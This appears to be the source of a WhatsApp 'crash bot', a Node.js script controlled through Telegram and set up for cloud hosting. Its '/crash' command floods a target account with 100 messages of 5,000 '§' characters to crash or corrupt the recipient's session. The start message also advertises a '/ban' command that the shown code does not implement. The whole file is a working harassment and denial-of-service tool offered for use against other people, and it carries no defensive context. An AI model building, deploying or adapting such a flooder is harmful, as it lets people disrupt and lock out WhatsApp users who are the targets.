const { Client, LocalAuth } = require('whatsapp-web.js');
const { Telegraf } = require('telegraf');
const qrcode = require('qrcode-terminal');

// Initialize with environment variables
const waClient = new Client({ 
    authStrategy: new LocalAuth(),
    puppeteer: { 
        args: ['--no-sandbox', '--disable-setuid-sandbox'] 
    } 
});

const tgBot = new Telegraf(process.env.TELEGRAM_BOT_TOKEN);

waClient.on('qr', (qr) => qrcode.generate(qr, { small: true }));
waClient.on('ready', () => console.log('WhatsApp Engine Online.'));

tgBot.command('start', (ctx) => ctx.reply('Bot Active. Use /crash <JID> or /ban <JID>'));

// The Payload Engine
tgBot.command('crash', async (ctx) => {
    const target = ctx.message.text.split(' ')[1];
    if (!target) return ctx.reply('Provide a JID, you moron.');
    
    await ctx.reply(`Initiating terminal crash sequence on ${target}...`);
    try {
        for(let i = 0; i < 100; i++) {
            await waClient.sendMessage(target, "§".repeat(5000));
        }
        ctx.reply('Target flooded. The session is likely corrupted.');
    } catch (e) {
        ctx.reply(`Error: ${e.message}`);
    }
});

// Port listener for cloud hosting (Render/Railway)
const express = require('express');
const app = express();
app.get('/', (req, res) => res.send('Bot is running.'));
app.listen(process.env.PORT || 8080, () => console.log('Web server active for uptime.'));

waClient.initialize();
tgBot.launch();
